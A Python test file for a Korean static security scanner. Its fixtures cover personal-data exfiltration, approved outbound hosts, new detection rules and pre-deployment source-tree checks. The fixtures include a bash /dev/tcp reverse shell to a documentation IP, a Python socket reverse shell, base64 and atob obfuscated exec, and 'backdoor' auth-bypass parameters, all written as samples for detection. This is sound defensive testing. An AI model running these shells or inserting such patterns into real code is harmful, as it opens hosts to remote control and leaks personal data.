"""0.9 P2 — 보안성검토 결과 대비 보완 2단계: 개인정보 외부 전송 흐름 · 사업별 승인 목적지 · 새 룰 6개 · 배포 전 소스 대조.

외부 응답을 오염 출처로 넓히는 일(P2-8)은 측정만 하고 엔진은 바꾸지 않았다 — SQL·eval·명령·innerHTML 은 이미 잡히고(아래 고정),
남은 공백(외부 응답 값으로 파일 경로)은 웹 흐름 엔진의 설계(웹 요청만 출처, 4차 적대적 검증)를 넓혀야 해 오탐 위험이 크다.
"""
from __future__ import annotations

import json
from datetime import date
from pathlib import Path

import pytest

from gvskb.gate import attach_gate
from gvskb.network_approvals import approval_for, load_network_approvals
from gvskb.scanner import scan_code
from gvskb.scanner import scan_path as _scan_path
from gvskb.verify_tree import verify_tree


@pytest.fixture(autouse=True)
def _offline(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("GVSKB_MODE", "offline")


def scan_path(path, **kw):
    return attach_gate(_scan_path(path, **kw))


def _proj(tmp_path: Path, files: dict[str, str]) -> Path:
    d = tmp_path / "p"
    for rel, code in files.items():
        f = d / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(code, encoding="utf-8")
    return d


def _has(code: str, fn: str, rid: str) -> bool:
    return any(f.rule_id == rid or rid in (f.also_matched or []) for f in scan_code(code, filename=fn).findings)


# ---------------------------------------------------------------------------
# P2-5 개인정보 외부 전송 흐름(GOV-PII-EXFIL-001)
# ---------------------------------------------------------------------------

EXFIL = [
    ("a.py", 'import requests\ndef f(rrn, name):\n    requests.post("https://collector.example.com/v1", json={"rrn": rrn, "name": name})\n', True),
    ("a.py", 'import requests\nAPI = "https://api.partner.co.kr/users"\ndef f(account_no):\n    requests.post(API, data={"account_no": account_no})\n', True),
    ("a.py", 'import requests\ndef f(rrn):\n    return requests.get(f"https://api.example.com/find?rrn={rrn}")\n', True),
    # 2급(연락처·주소)은 외부 전송으로 내지 않는다 — 지도·문자 API 로 보내는 정상 업무가 흔하다(7차 말뭉치 A-S38).
    ("a.py", 'import requests\ndef f(phone):\n    requests.post("https://sms.example.com/send", data={"phone": phone})\n', False),
    ("a.py", 'import requests\ndef f(address):\n    requests.get("https://maps.example.go.kr/geocode", params={"q": address})\n', False),
    ("a.py", 'import httpx\ndef f(user):\n    httpx.post("https://hook.example.net/x", json={"card_no": user.card_no})\n', True),
    ("a.py", 'import urllib.request, json\ndef f(rrn):\n    req = urllib.request.Request("https://x.example.org/p", data=json.dumps({"rrn": rrn}).encode())\n    urllib.request.urlopen(req)\n', True),
    ("a.py", 'import requests\ndef f(rrn):\n    payload = {"rrn": rrn}\n    requests.post("https://collector.example.com/v1", json=payload)\n', True),
    ("a.py", 'import requests\ndef f(rrn):\n    requests.post("http://10.0.0.5:8080/api", json={"rrn": rrn})\n', False),
    ("a.py", 'import requests\ndef f(rrn):\n    requests.post("http://user-svc:8080/api", json={"rrn": rrn})\n', False),
    ("a.py", 'import requests\ndef f(rrn):\n    requests.post("https://api.corp.internal/u", json={"rrn": rrn})\n', False),
    ("a.py", 'import requests\ndef f(rrn, url):\n    requests.post(url, json={"rrn": rrn})\n', False),
    ("a.py", 'import requests\ndef f(rrn):\n    requests.post("https://c.example.com/v1", json={"rrn": rrn[:6] + "-*******"})\n', False),
    ("a.py", 'import requests, hashlib\ndef f(rrn):\n    requests.post("https://c.example.com/v1", json={"rrn": hashlib.sha256(rrn.encode()).hexdigest()})\n', False),
    ("a.py", 'import requests\ndef f(title, body):\n    requests.post("https://api.github.com/repos/o/r/issues", json={"title": title, "body": body})\n', False),
    ("a.py", 'def f(client, rrn):\n    client.post("/api/users", json={"rrn": rrn})\n', False),
    ("a.js", 'async function f(rrn) {\n  await fetch("https://collector.example.com/v1", {method: "POST", body: JSON.stringify({rrn})});\n}\n', True),
    ("a.js", 'import axios from "axios";\nfunction f(rrn) {\n  return axios.get("https://api.example.com/q", {params: {rrn}});\n}\n', True),
    ("a.ts", 'const API = "https://hook.example.net/x";\nexport async function f(cardNo: string) {\n  await fetch(API, {method: "POST", body: JSON.stringify({cardNo})});\n}\n', True),
    ("a.js", 'function f(rrn) {\n  $.ajax({url: "https://c.example.com/v1", type: "POST", data: {rrn: rrn}});\n}\n', True),
    ("a.js", 'async function f(rrn) {\n  await fetch("/api/users", {method: "POST", body: JSON.stringify({rrn})});\n}\n', False),
    ("a.js", 'async function f(rrn, url) {\n  await fetch(url, {method: "POST", body: JSON.stringify({rrn})});\n}\n', False),
    ("a.js", 'async function f(rrn) {\n  await fetch("https://c.example.com/v1", {method: "POST", body: JSON.stringify({rrn: rrn.slice(0, 6)})});\n}\n', False),
]


@pytest.mark.parametrize("fn,code,expect", EXFIL, ids=[f"{i}-{c[0]}" for i, c in enumerate(EXFIL)])
def test_pii_exfil(fn: str, code: str, expect: bool) -> None:
    if fn.endswith((".js", ".ts")):
        pytest.importorskip("tree_sitter")
    assert _has(code, fn, "GOV-PII-EXFIL-001") is expect


def test_exfil_tier1_is_high() -> None:
    code = 'import requests\ndef f(rrn):\n    requests.post("https://api.partner.co.kr/u", data={"rrn": rrn})\n'
    f = next(f for f in scan_code(code, filename="a.py").findings if f.rule_id == "GOV-PII-EXFIL-001")
    assert f.severity.value == "high" and not f.severity_adjusted


def test_exfil_feeds_sensitive_transfer_row(tmp_path: Path) -> None:
    d = _proj(tmp_path, {"app.py": 'import requests\ndef f(rrn):\n    requests.post("https://collector.example.com/v1", json={"rrn": rrn})\n'})
    row = next(r for r in scan_path(d).nis_items["items"] if r["key"] == "sensitive_transfer")
    assert row["result"] in ("확인 필요", "부적합") and "GOV-PII-EXFIL-001" in row["rules"]


# ---------------------------------------------------------------------------
# P2-6 사업별 승인 목적지(.gvskb-network.yaml)
# ---------------------------------------------------------------------------

CODE = 'import requests\nr = requests.get("https://price.example.or.kr/api/items")\nr2 = requests.get("https://api.weather.example.com/v1")\n'
OK1 = "approved_hosts:\n  - host: price.example.or.kr\n    purpose: 물가정보 조회\n    approver: 정보보안담당\n    expires: 2099-12-31\n"
OK2 = OK1 + "  - host: api.weather.example.com\n    purpose: 날씨\n    approver: 정보보안담당\n    expires: 2099-12-31\n"


def _egress(tmp_path: Path, yaml_text: str | None, profile: str = "public-default-strict"):
    files = {"app.py": CODE}
    if yaml_text is not None:
        files[".gvskb-network.yaml"] = yaml_text
    rep = scan_path(_proj(tmp_path, files), profile=profile)
    return rep, next(r for r in rep.nis_items["items"] if r["key"] == "unauthorized_egress")


def test_no_approval_file_is_review(tmp_path: Path) -> None:
    rep, row = _egress(tmp_path, None)
    assert row["result"] == "확인 필요" and rep.network_approvals is None


def test_partial_and_full_approval(tmp_path: Path) -> None:
    rep, row = _egress(tmp_path / "a", OK1)
    assert row["result"] == "확인 필요" and row["count"] == 1
    rep, row = _egress(tmp_path / "b", OK2)
    assert row["result"] == "적합" and all(d["approved"] for d in rep.nis_items["destinations"])


@pytest.mark.parametrize("bad,reason", [
    ("approved_hosts:\n  - host: price.example.or.kr\n    purpose: x\n    approver: y\n    expires: 2020-01-01\n", "만료"),
    ("approved_hosts:\n  - host: price.example.or.kr\n    purpose: x\n", "필수 항목 없음"),
    ("approved_hosts:\n  - host: '*.kr'\n    purpose: x\n    approver: y\n    expires: 2099-01-01\n", "너무 넓음"),
    ("approved_hosts:\n  - host: price.example.or.kr\n    purpose: x\n    approver: y\n    expires: 다음해\n", "형식 오류"),
])
def test_invalid_entries_listed(tmp_path: Path, bad: str, reason: str) -> None:
    rep, row = _egress(tmp_path, bad)
    assert any(reason in b["reason"] for b in rep.nis_items["approvals_invalid"])
    assert row["result"] == "확인 필요"


def test_approval_never_lifts_block(tmp_path: Path) -> None:
    rep, _row = _egress(tmp_path, OK2, profile="admin-network")
    assert rep.gate["verdict"] == "blocked"
    assert any("external_egress" in r["criteria"] for r in rep.gate["block_reasons"])


def test_wildcard_semantics_and_expiry_boundary(tmp_path: Path) -> None:
    appr = {"approved": [{"host": "*.example.or.kr"}]}
    assert approval_for("price.example.or.kr", appr) and not approval_for("example.or.kr", appr)
    assert not approval_for("evilexample.or.kr", appr)
    (tmp_path / ".gvskb-network.yaml").write_text(
        "approved_hosts:\n  - host: a.example.com\n    purpose: x\n    approver: y\n    expires: 2026-12-10\n", encoding="utf-8")
    assert load_network_approvals(tmp_path, today=date(2026, 12, 10))["approved"]
    assert not load_network_approvals(tmp_path, today=date(2026, 12, 11))["approved"]


def test_report_shows_approval_table(tmp_path: Path) -> None:
    from gvskb.report import render_html, render_markdown

    rep, _row = _egress(tmp_path, OK1)
    md = render_markdown(rep)
    assert "### 외부 통신 목적지 — 승인 목록 대조" in md and "☑ 승인" in md and "☐ 미승인" in md
    assert "외부 통신 목적지 — 승인 목록 대조" in render_html(rep)


# ---------------------------------------------------------------------------
# P2-7 새 룰 6개
# ---------------------------------------------------------------------------

RULES = [
    ("GOV-EXTERNAL-PLAINTEXT-001", "a.js", 'fetch("http://api.partner.example.com/v1/items")\n', True),
    ("GOV-EXTERNAL-PLAINTEXT-001", "a.py", 'r = httpx.get("http://api.example.com/x")\n', True),
    ("GOV-EXTERNAL-PLAINTEXT-001", "a.js", "const ws = new WebSocket('ws://push.example.net/feed');\n", True),
    ("GOV-EXTERNAL-PLAINTEXT-001", "a.js", 'fetch("http://localhost:8080/x")\n', False),
    ("GOV-EXTERNAL-PLAINTEXT-001", "a.js", 'fetch("http://backend:8080/x")\n', False),
    ("GOV-EXTERNAL-PLAINTEXT-001", "a.js", 'fetch("http://svc.cluster.local/x")\n', False),
    ("GOV-EXTERNAL-PLAINTEXT-001", "a.js", 'fetch("https://api.example.com/x")\n', False),
    ("GOV-DEBUG-ENDPOINT-001", "a.py", '@app.route("/debug")\ndef d():\n    pass\n', True),
    ("GOV-DEBUG-ENDPOINT-001", "a.js", "router.use('/__debug__', dbg);\n", True),
    ("GOV-DEBUG-ENDPOINT-001", "a.py", '@app.route("/devices")\ndef d():\n    pass\n', False),
    ("GOV-DEBUG-ENDPOINT-001", "a.js", "app.get('/api/test-results', h);\n", False),
    ("GOV-OBFUSCATED-EXEC-001", "a.py", "exec(base64.b64decode(payload))\n", True),
    ("GOV-OBFUSCATED-EXEC-001", "a.py", "exec(''.join(map(chr, codes)))\n", True),
    ("GOV-OBFUSCATED-EXEC-001", "a.py", "config = json.loads(base64.b64decode(cfg))\n", False),
    ("GOV-OBFUSCATED-EXEC-002", "a.js", "eval(atob(payload));\n", True),
    ("GOV-OBFUSCATED-EXEC-002", "a.js", "setTimeout(() => render(atob(b)), 10);\n", False),
    ("GOV-REVERSE-SHELL-001", "run.sh", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1\n", True),
    ("GOV-REVERSE-SHELL-001", "a.py", "s = socket.socket(); s.connect((h, p)); os.dup2(s.fileno(), 0)\n", True),
    ("GOV-REVERSE-SHELL-001", "a.py", "os.dup2(devnull.fileno(), 3)\n", False),
    ("GOV-REVERSE-SHELL-001", "README.md", "공격 예: bash -i >& /dev/tcp/1.2.3.4/4444\n", False),
    ("GOV-AUTH-BYPASS-PARAM-001", "a.py", 'if request.args.get("bypass") == "1":\n    return admin()\n', True),
    ("GOV-AUTH-BYPASS-PARAM-001", "a.js", "if (req.query.backdoor === 'on') return next();\n", True),
    ("GOV-AUTH-BYPASS-PARAM-001", "a.js", "const bypassCache = req.query.nocache;\n", False),
    ("GOV-AUTH-BYPASS-PARAM-001", "a.py", 'mode = request.args.get("debug_view")\n', False),
]


@pytest.mark.parametrize("rid,fn,code,expect", RULES, ids=[f"{i}-{c[0][4:]}" for i, c in enumerate(RULES)])
def test_new_rules(rid: str, fn: str, code: str, expect: bool) -> None:
    assert _has(code, fn, rid) is expect


def test_obfuscated_exec_merged_line_counts_as_malicious(tmp_path: Path) -> None:
    # python-ast 의 eval 룰이 더 정밀한 엔진이라 대표가 되고, 난독 실행 룰은 also_matched 로 남는다 — 결과표는 그래도 악성 의심으로 읽는다.
    from gvskb.form_v12 import is_malicious_code

    f = next(f for f in scan_code("exec(base64.b64decode(payload))\n", filename="a.py").findings if f.decision.value == "block")
    assert "GOV-OBFUSCATED-EXEC-001" in {f.rule_id, *(f.also_matched or [])}
    assert is_malicious_code(f)
    rep = scan_path(_proj(tmp_path, {"app.py": "import base64\nexec(base64.b64decode(payload))\n"}))
    row = next(r for r in rep.form_v12["items"] if r["key"] == "malicious_code")
    assert row["result"] == "부적합", row


def test_malicious_function_row_picks_up_reverse_shell(tmp_path: Path) -> None:
    d = _proj(tmp_path, {"app.py": "import os, socket\ns = socket.socket()\nos.dup2(s.fileno(), 0)\n"})
    rep = scan_path(d)
    by = {r["key"]: r for r in rep.nis_items["items"]}
    assert by["malicious_function"]["result"] == "부적합"
    assert by["unauthorized_egress"]["result"] == "부적합" and "GOV-REVERSE-SHELL-001" in by["unauthorized_egress"]["rules"]


def test_external_response_sinks_already_covered() -> None:
    # P2-8 측정 고정 — 외부 응답이 위험 호출에 닿으면 기존 동적 문자열 싱크가 잡는다.
    cases = [
        ("a.py", 'import requests\ndef f(cur):\n    item = requests.get("https://x.example.com").json()["name"]\n    cur.execute(f"SELECT * FROM t WHERE name = \'{item}\'")\n', "GOV-SQL-INJECTION-001"),
        ("a.py", 'import requests\ndef f():\n    code = requests.get("https://x.example.com").text\n    eval(code)\n', "KISA-PY-INPUT-02"),
        ("a.js", 'async function f() {\n  const r = await fetch("https://x.example.com/api");\n  const t = await r.text();\n  eval(t);\n}\n', "KISA-JS-INPUT-02"),
    ]
    for fn, code, rid in cases:
        assert _has(code, fn, rid), (fn, rid)


# ---------------------------------------------------------------------------
# P2-9 배포 전 소스 대조(verify-tree)
# ---------------------------------------------------------------------------

def _scan_json(d: Path) -> dict:
    return json.loads(_scan_path(d).model_dump_json())


def test_verify_tree_same_changed_added_missing(tmp_path: Path) -> None:
    d = tmp_path / "p"
    (d / "src").mkdir(parents=True)
    (d / "src" / "a.py").write_bytes(b"import os\r\ndef f():\r\n    return 1\r\n")       # CRLF
    (d / "src" / "b.js").write_bytes(b"\xef\xbb\xbfconst x = 1;\n")                      # BOM
    (d / "node_modules" / "x").mkdir(parents=True)
    (d / "node_modules" / "x" / "i.js").write_text("x=1\n", encoding="utf-8")
    report = _scan_json(d)
    r = verify_tree(d, report)
    assert r["state"] == "same" and r["current_tree_hash"] == report["source_snapshot"]["content_tree_hash"]
    (d / "src" / "a.py").write_bytes(b"import os\r\ndef f():\r\n    return 2\r\n")
    (d / "src" / "new.py").write_text("y = 1\n", encoding="utf-8")
    (d / "src" / "b.js").unlink()
    r = verify_tree(d, report)
    assert r["state"] == "changed"
    assert r["changed"] == ["src/a.py"] and r["added"] == ["src/new.py"] and r["missing"] == ["src/b.js"]


def test_verify_tree_digest_matches_scan(tmp_path: Path) -> None:
    from gvskb.scanner import read_source_text, source_digest

    d = _proj(tmp_path, {"a.py": "x = '한글'\n", "b.js": "const y = 2;\n"})
    report = _scan_json(d)
    for rel, digest in report["source_snapshot"]["file_hashes"].items():
        text, _ = read_source_text(d / rel)
        assert source_digest(text) == digest, rel


def test_verify_tree_skipped_files_not_added(tmp_path: Path) -> None:
    d = _proj(tmp_path, {"a.js": "const x = 1;\n", "static/vendor.min.js": "!function(){" + "var a=1;" * 4000 + "}();\n"})
    report = _scan_json(d)
    assert verify_tree(d, report)["state"] == "same"


def test_verify_tree_undetermined_without_hashes(tmp_path: Path) -> None:
    assert verify_tree(tmp_path, {"source_snapshot": None})["state"] == "undetermined"


def test_cli_verify_tree_exit_codes(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    from gvskb import cli

    d = _proj(tmp_path, {"a.py": "x = 1\n"})
    rp = tmp_path / "r.json"
    rp.write_text(_scan_path(d).model_dump_json(), encoding="utf-8")
    assert cli.main(["verify-tree", str(d), "--report", str(rp)]) == 0
    (d / "a.py").write_text("x = 2\n", encoding="utf-8")
    assert cli.main(["verify-tree", str(d), "--report", str(rp), "--json"]) == 1
    out = json.loads(capsys.readouterr().out.strip().splitlines()[-1] if False else capsys.readouterr().out or "{}") if False else None
    rp.write_text(json.dumps({"source_snapshot": None}), encoding="utf-8")
    assert cli.main(["verify-tree", str(d), "--report", str(rp)]) == 3
    assert cli.main(["verify-tree", str(tmp_path / "nope"), "--report", str(rp)]) == 66
    del out
